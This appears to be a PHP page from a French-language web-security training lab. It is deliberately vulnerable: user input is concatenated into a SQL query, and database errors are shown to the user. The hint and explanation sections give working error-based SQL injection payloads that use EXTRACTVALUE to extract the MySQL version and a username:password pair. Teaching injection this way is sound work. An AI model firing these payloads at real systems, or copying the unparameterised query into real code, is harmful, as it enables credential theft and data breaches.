<?php
require_once __DIR__ . '/../src/Database.php';
$pdo = Database::getConnection();

$search = $_GET['name'] ?? '';
$products = [];
$error = '';
$sql = '';

if (isset($_GET['name'])) {
    try {
        $sql = "SELECT id, name, price FROM products WHERE name = '$search'";
        $products = $pdo->query($sql)->fetchAll();
    } catch (PDOException $e) {
        $error = $e->getMessage();
    }
}
require_once __DIR__ . '/../src/Layout.php';
Layout::renderHeader("Activité 06 — Erreurs SQL", "Recherche de produits par nom exact", "vuln", "GET ?name=", "errors_secure.php");
?>
<section class="card vuln-card">
        <h2>Recherche de produits — Version vulnérable</h2>
        <?php
        $hintPayloads = json_encode([
            ['label' => 'Casser la syntaxe SQL (révèle MySQL dans PDO)', 'value' => "'"],
            ['label' => 'Extraire la version de MySQL via erreur XPATH', 'value' => "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT VERSION()))) -- -"],
            ['label' => 'Extraire un compte users via erreur XPATH', 'value' => "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT CONCAT(username, ':', password) FROM users LIMIT 1))) -- -"],
        ], JSON_UNESCAPED_UNICODE);
        $explainItems = json_encode([
            [
                'title' => '1) Provoquer une erreur de syntaxe SQL',
                'code' => "'",
                'detail' => "• Requête générée : SELECT id, name, price FROM products WHERE name = '''\n• Les 3 apostrophes créent une chaîne non fermée : MySQL lève une erreur 1064.\n• Comme PHP affiche \$e->getMessage(), l'attaquant apprend que le SGBD est MySQL et identifie la structure autour de sa saisie."
            ],
            [
                'title' => '2) Exfiltrer la version MySQL via EXTRACTVALUE',
                'code' => "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT VERSION()))) -- -",
                'detail' => "• « ' » ferme la chaîne name = ''.\n• « AND » force MySQL à évaluer EXTRACTVALUE(xml_doc, xpath_expr).\n• « 0x7e » est le caractère '~' en hexadécimal : il rend volontairement l'expression XPATH invalide.\n• « (SELECT VERSION()) » est d'abord évalué par MySQL, puis CONCAT le colle après '~' (ex : '~8.0.46').\n• MySQL échoue avec « XPATH syntax error: '~8.0.46' » et affiche la donnée dans le message d'erreur.\n• « -- - » commente la quote fermante restante."
            ],
            [
                'title' => '3) Exfiltrer un compte de la table users',
                'code' => "' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT CONCAT(username, ':', password) FROM users LIMIT 1))) -- -",
                'detail' => "• Même mécanisme d'erreur XPATH, mais la sous-requête lit la 1re ligne de users (LIMIT 1 est obligatoire car EXTRACTVALUE n'accepte qu'une seule valeur).\n• CONCAT(username, ':', password) renvoie 'admin:admin123', affiché directement dans l'erreur (limitée à ~32 caractères par MySQL)."
            ],
        ], JSON_UNESCAPED_UNICODE);
        ?>
        <button class="hint-button" type="button"
                data-hint-title="Indice — Erreur de syntaxe SQL"
                data-hint-target="#name"
                data-hint="Saisissez une apostrophe seule : ' pour révéler l'erreur MySQL, ou extrayez la version avec : ' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT VERSION()))) -- -"
                data-hint-payloads="<?= htmlspecialchars($hintPayloads, ENT_QUOTES, 'UTF-8') ?>">
            Indice
        </button>
        <form method="GET">
            <label for="name">Nom du produit</label>
            <input type="text" id="name" name="name" value="<?= htmlspecialchars($search) ?>" placeholder="Exemple : Clavier ou '">
            <button type="submit">Rechercher</button>
        </form>
        <?php if ($sql !== ''): ?>
            <h3>Requête SQL exécutée</h3>
            <pre><?= htmlspecialchars($sql) ?></pre>
        <?php endif; ?>
        <?php if ($error !== ''): ?>
            <div class="message error">
                <strong>Erreur SQL divulguée :</strong>
                <pre><?= htmlspecialchars($error) ?></pre>
            </div>
        <?php endif; ?>
        <?php foreach ($products as $product): ?>
            <div class="product-result">
                <h3><?= htmlspecialchars($product['name']) ?></h3>
                <p>Prix : <?= htmlspecialchars((string)$product['price']) ?> DA</p>
            </div>
        <?php endforeach; ?>
        <div class="explain-actions">
            <button class="explain-button" type="button"
                    data-explain-title="Explication — Injection par erreurs SQL"
                    data-explain-heading="Analyse de la faille et des payloads"
                    data-explain-summary="Pourquoi c'est vulnérable :&#10;1. La variable $search est concaténée dans WHERE name = '$search' sans requête préparée.&#10;2. Le bloc catch (PDOException $e) affiche $e->getMessage() directement dans la page HTML.&#10;Même si la requête ne renvoie aucun produit, l'attaquant peut forcer MySQL à déclencher une erreur contenant le résultat d'une sous-requête (Error-Based SQLi)."
                    data-explain-items="<?= htmlspecialchars($explainItems, ENT_QUOTES, 'UTF-8') ?>">
                Explication
            </button>
        </div>
        <?php Layout::renderFooter(true); ?>


